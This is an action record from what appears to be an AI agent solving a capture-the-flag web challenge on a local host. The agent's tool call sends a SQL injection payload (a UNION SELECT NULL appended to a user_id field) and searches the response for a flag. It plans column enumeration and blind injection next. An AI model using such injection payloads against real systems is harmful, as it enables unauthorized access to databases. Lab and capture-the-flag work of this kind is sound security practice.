# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: ORDER BY未报错说明可能非标准SQL或列数较大，改用UNION SELECT NULL直接探测回显

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若仍302/dashboard则尝试增加NULL数量或切换盲注","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"POST","post-params":"username=test\u0026user_id=10032' UNION SELECT NULL--\u0026password=test","redirect-times":0,"regexp-match":"(flag\\{|error|SQL|syntax|Welcome|dashboard|None)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32804/password/test"},"human_readable_thought":"ORDER BY未报错说明可能非标准SQL或列数较大，改用UNION SELECT NULL直接探测回显","identifier":"sqli_union_null_test","next_movements":[{"id":"sqli_union_column_enum","op":"doing"}]}
```

